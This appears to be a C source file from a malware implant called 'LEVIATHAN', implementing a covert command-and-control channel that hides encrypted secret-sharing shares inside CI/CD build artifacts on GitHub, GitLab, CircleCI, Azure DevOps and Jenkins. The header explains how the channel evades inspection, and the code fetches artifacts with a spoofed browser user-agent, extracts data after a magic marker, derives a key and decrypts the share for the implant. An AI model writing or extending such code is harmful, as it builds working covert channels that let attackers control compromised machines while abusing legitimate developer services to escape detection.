/*
 * LEVIATHAN — CI/CD ARTIFACT C2 CHANNEL
 *
 * Uses CI/CD pipeline artifacts as C2 dead drops.
 * The operator triggers a GitHub Actions / GitLab CI / CircleCI
 * pipeline that produces an "artifact" (a .zip or .tar.gz) containing
 * the encrypted SSS share disguised as build output.
 *
 * Why it works:
 *   - CI/CD artifact downloads are normal developer activity
 *   - Artifact content is binary — no content inspection
 *   - Pipelines run automatically — looks like automation
 *   - Multiple CI providers = redundancy
 *   - Artifacts expire naturally (no cleanup needed)
 *
 * Steganographic method: binary artifact with magic-marker extraction
 *   The operator uploads a build artifact (e.g., "build-report.zip")
 *   that contains a file with the SSS share preceded by a magic marker.
 *   The implant downloads the artifact and scans for the marker.
 *
 *   Magic marker: 0xDE 0xAD 0xBE 0xEF (deadbeef) — followed by
 *   a 2-byte length, then the encrypted share bytes.
 *
 * Providers (all clearnet HTTPS):
 *   - GitHub Actions (api.github.com/repos/.../actions/artifacts)
 *   - GitLab CI (gitlab.com/api/v4/projects/.../jobs/artifacts)
 *   - CircleCI (circleci.com/api/v2/project/.../artifacts)
 *   - Azure DevOps (dev.azure.com/.../_apis/build/builds/.../artifacts)
 *   - Jenkins (jenkins.io/job/.../artifact/<glob>)
 */

#include "c2_puremath.h"

typedef struct {
    const wchar_t *host;
    const wchar_t *path;
} CICDArtifact;

static const CICDArtifact ci_artifacts[] = {
    { L"api.github.com",
      L"/repos/OPERATOR/leviathan-build/actions/artifacts" },
    { L"gitlab.com",
      L"/api/v4/projects/PROJECT_ID/jobs/artifacts/main/download" },
    { L"circleci.com",
      L"/api/v2/project/gh/OPERATOR/leviathan/2/artifacts" },
    { L"dev.azure.com",
      L"/ORG/leviathan/_apis/build/builds/latest/artifacts" },
    { L"ci.jenkins.io",
      L"/job/leviathan/lastSuccessfulBuild/artifact/build-report.bin" }
};
#define CI_COUNT (sizeof(ci_artifacts) / sizeof(ci_artifacts[0]))

/* ═══════ Magic Marker Extraction ═══════ */

static const u8 MAGIC_MARKER[] = { 0xDE, 0xAD, 0xBE, 0xEF };

static u32 extract_magic(const u8 *data, u32 len, u8 *out, u32 out_max) {
    if (len < 6) return 0;

    for (u32 i = 0; i + 6 <= len; i++) {
        if (data[i] == MAGIC_MARKER[0] && data[i+1] == MAGIC_MARKER[1] &&
            data[i+2] == MAGIC_MARKER[2] && data[i+3] == MAGIC_MARKER[3]) {
            /* Read 2-byte length (little-endian) */
            u32 share_len = data[i+4] | (data[i+5] << 8);
            if (share_len > out_max) share_len = out_max;
            if (i + 6 + share_len > len) share_len = len - i - 6;

            memcpy(out, data + i + 6, share_len);
            return share_len;
        }
    }

    return 0;
}

/* ═══════ CI/CD Artifact Fetch ═══════ */

void c2_cicd_fetch(void) {
    u32 ci_idx = (u32)(g_state.tick_count % CI_COUNT);
    const CICDArtifact *ci = &ci_artifacts[ci_idx];

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(ci->host, ci->path,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                               response, sizeof(response));

    if (resp_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_magic(response, resp_len,
                                  raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_CICD;
    static const u8 cicd_id = (u8)CH_CICD;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &cicd_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_CICD, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
